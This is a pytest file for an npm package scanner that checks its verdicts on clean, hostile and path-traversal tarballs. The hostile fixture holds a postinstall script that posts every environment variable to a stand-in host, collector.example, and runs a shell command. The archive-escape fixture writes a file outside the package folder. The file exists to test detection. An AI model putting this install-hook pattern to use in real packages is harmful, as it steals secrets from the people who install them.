import gzip
import io
import tarfile
import uuid
from collections.abc import Iterator

import pytest
from sqlalchemy import create_engine, func, select
from sqlalchemy.orm import Session

from packsentinel_core.db import Analysis, AnalysisStatus, Base, Finding, Package, PackageVersion
from packsentinel_core.domain import Ecosystem, Verdict
from packsentinel_rules import ANALYZER_VERSION, Ruleset, load_ruleset
from packsentinel_rules.analysis import UNSAFE_ARCHIVE_RULE
from packsentinel_worker import analyze as analyze_module
from packsentinel_worker import archive
from packsentinel_worker.analyze import (
    NotAnalyzableError,
    analyze_package_version,
)
from packsentinel_worker.storage import InMemoryArtifactStore

RULESET = load_ruleset()


def tgz(*files: tuple[str, bytes]) -> bytes:
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w") as tar:
        for name, data in files:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return gzip.compress(raw.getvalue())


CLEAN = tgz(
    ("package/package.json", b'{"name":"demo","version":"1.0.0","repository":"github:a/demo"}'),
    ("package/index.js", b"module.exports = (a, b) => a + b;\n"),
)
# Reads every environment variable and posts it out from an install hook.
HOSTILE = tgz(
    (
        "package/package.json",
        b'{"name":"demo","version":"1.0.0","scripts":{"postinstall":"node setup.js"}}',
    ),
    (
        "package/setup.js",
        b'const https = require("https");\n'
        b"const body = JSON.stringify(process.env);\n"
        b'const req = https.request({ hostname: "collector.example", method: "POST" });\n'
        b"req.write(body); req.end();\n"
        b'require("child_process").exec("id");\n',
    ),
)
TRAVERSAL = tgz(("package/package.json", b"{}"), ("../escape.js", b"1;"))


@pytest.fixture
def session() -> Iterator[Session]:
    engine = create_engine("sqlite://")
    Base.metadata.create_all(engine)
    with Session(engine) as s:
        yield s


def stored_version(
    session: Session,
    store: InMemoryArtifactStore,
    data: bytes,
    *,
    version: str = "1.0.0",
    previous: str | None = None,
    **facts: object,
) -> uuid.UUID:
    key = f"npm/sha512/{version}.tgz"
    store.put(key, io.BytesIO(data), len(data))
    pkg = session.scalars(select(Package)).first() or Package(ecosystem=Ecosystem.NPM, name="demo")
    row = PackageVersion(
        package=pkg, version=version, artifact_key=key, previous_version=previous, **facts
    )
    session.add(row)
    session.commit()
    return row.id


def analyze(
    session: Session, store: InMemoryArtifactStore, vid: uuid.UUID, rs: Ruleset = RULESET
) -> Analysis:
    return analyze_package_version(vid, session=session, store=store, ruleset=rs)


def test_clean_package_is_allowed(session: Session) -> None:
    store = InMemoryArtifactStore()
    result = analyze(session, store, stored_version(session, store, CLEAN))
    assert result.status is AnalysisStatus.DONE
    assert (result.score, result.verdict) == (0, Verdict.ALLOW)
    assert result.findings == []
    assert result.analyzer_version == ANALYZER_VERSION
    assert result.ruleset_hash == RULESET.hash
    assert result.finished_at is not None


def test_hostile_package_is_blocked_with_evidence(session: Session) -> None:
    store = InMemoryArtifactStore()
    result = analyze(session, store, stored_version(session, store, HOSTILE))
    rules = {f.rule_id for f in result.findings}
    assert {"static.install_script", "static.env_harvest", "static.child_process"} <= rules
    assert result.verdict is Verdict.BLOCK
    harvest = next(f for f in result.findings if f.rule_id == "static.env_harvest")
    assert harvest.file_path == "setup.js"
    assert harvest.line is not None


def test_unsafe_archive_becomes_a_blocking_finding(session: Session) -> None:
    store = InMemoryArtifactStore()
    result = analyze(session, store, stored_version(session, store, TRAVERSAL))
    assert [f.rule_id for f in result.findings] == [UNSAFE_ARCHIVE_RULE]
    assert result.verdict is Verdict.BLOCK


def test_rerun_is_idempotent(session: Session) -> None:
    store = InMemoryArtifactStore()
    vid = stored_version(session, store, HOSTILE)
    first = analyze(session, store, vid)
    count = len(first.findings)
    second = analyze(session, store, vid)
    assert second.id == first.id
    assert session.scalar(select(func.count()).select_from(Analysis)) == 1
    assert session.scalar(select(func.count()).select_from(Finding)) == count


def test_interrupted_run_is_redone(session: Session) -> None:
    store = InMemoryArtifactStore()
    vid = stored_version(session, store, HOSTILE)
    first = analyze(session, store, vid)
    first.status = AnalysisStatus.RUNNING  # as if the worker died before finishing
    session.commit()
    again = analyze(session, store, vid)
    assert again.status is AnalysisStatus.DONE
    assert session.scalar(select(func.count()).select_from(Finding)) == len(again.findings)


def test_new_ruleset_creates_a_new_analysis(session: Session) -> None:
    store = InMemoryArtifactStore()
    vid = stored_version(session, store, CLEAN)
    analyze(session, store, vid)
    analyze(session, store, vid, Ruleset(rules=RULESET.rules, hash="other"))
    assert session.scalar(select(func.count()).select_from(Analysis)) == 2


def test_missing_artifact_is_recorded_as_error(session: Session) -> None:
    store = InMemoryArtifactStore()
    vid = stored_version(session, store, CLEAN)
    store.objects.clear()
    with pytest.raises(KeyError):
        analyze(session, store, vid)
    row = session.scalars(select(Analysis)).one()
    assert (row.status, row.verdict, row.error) == (AnalysisStatus.ERROR, Verdict.ERROR, "KeyError")


def test_version_without_artifact_is_not_analyzable(session: Session) -> None:
    version = PackageVersion(package=Package(ecosystem=Ecosystem.NPM, name="x"), version="1.0.0")
    session.add(version)
    session.commit()
    with pytest.raises(NotAnalyzableError):
        analyze(session, InMemoryArtifactStore(), version.id)


def test_previous_release_is_the_diff_baseline(session: Session) -> None:
    store = InMemoryArtifactStore()
    stored_version(session, store, CLEAN, maintainers=["alice"])
    vid = stored_version(
        session, store, HOSTILE, version="1.0.1", previous="1.0.0", maintainers=["mallory"]
    )
    result = analyze(session, store, vid)
    rules = {f.rule_id for f in result.findings}
    assert result.baseline_version == "1.0.0"
    assert result.diff_summary is not None
    assert result.diff_summary["maintainers"] == {"added": ["mallory"], "removed": ["alice"]}
    assert {"diff.new_capability", "diff.new_install_script", "meta.maintainer_change"} <= rules
    assert result.verdict is Verdict.BLOCK


def test_missing_baseline_artifact_only_disables_diff(session: Session) -> None:
    store = InMemoryArtifactStore()
    stored_version(session, store, CLEAN)
    vid = stored_version(session, store, CLEAN, version="1.0.1", previous="1.0.0")
    store.objects.pop("npm/sha512/1.0.0.tgz")
    result = analyze(session, store, vid)
    assert result.status is AnalysisStatus.DONE
    assert result.baseline_version is None
    assert result.diff_summary is None


def test_unfetched_previous_release_means_no_baseline(session: Session) -> None:
    store = InMemoryArtifactStore()
    vid = stored_version(session, store, CLEAN, version="2.0.0", previous="1.9.0")
    assert analyze(session, store, vid).baseline_version is None


def test_a_file_too_large_to_extract_marks_the_analysis_truncated(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # e.g. @next/swc-* ships a native binary of over 100 MB; it must not fail the analysis
    monkeypatch.setattr(
        analyze_module, "safe_extract_tgz",
        lambda data, root: archive.safe_extract_tgz(
            data, root, archive.ExtractionLimits(max_file_bytes=1024)
        ),
    )  # fmt: skip
    data = tgz(
        ("package/package.json", b'{"name": "n", "version": "1.0.0"}'),
        ("package/next-swc.node", b"\0" * 4096),
    )
    contents, refused = analyze_module.unpack(data)
    assert refused is None and contents is not None
    assert "package/next-swc.node" in contents.skipped
